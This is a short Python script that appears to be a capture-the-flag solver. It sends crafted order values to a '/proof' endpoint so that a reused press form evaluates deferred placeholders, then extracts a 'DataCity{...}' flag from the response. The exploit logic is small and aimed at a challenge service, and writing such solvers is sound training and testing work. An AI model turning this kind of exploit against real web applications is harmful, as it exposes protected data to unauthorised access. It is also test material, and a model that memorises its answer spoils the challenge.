#!/usr/bin/env python3
"""Reuse a press form so deferred recipient placeholders are evaluated in the final proof."""
import re
import sys
from urllib.parse import urlencode
from urllib.request import urlopen

FLAG_RE = re.compile(r'DataCity\{[0-9A-Za-z_]+\}')


def solve(base):
    def proof(order):
        with urlopen(base + '/proof', urlencode({'order': order, 'action': 'print'}).encode(), timeout=15) as response:
            return response.read().decode()

    baseline = proof('1/14 1/27')
    if FLAG_RE.search(baseline):
        raise RuntimeError('Open proofs unexpectedly contain the editorial code')
    result = proof('1/14 1/27 1/71')
    match = FLAG_RE.search(result)
    if not match:
        raise RuntimeError('The reused form did not produce the editorial proof')
    return match.group(0)


if __name__ == '__main__':
    print(solve(sys.argv[1].rstrip('/')))
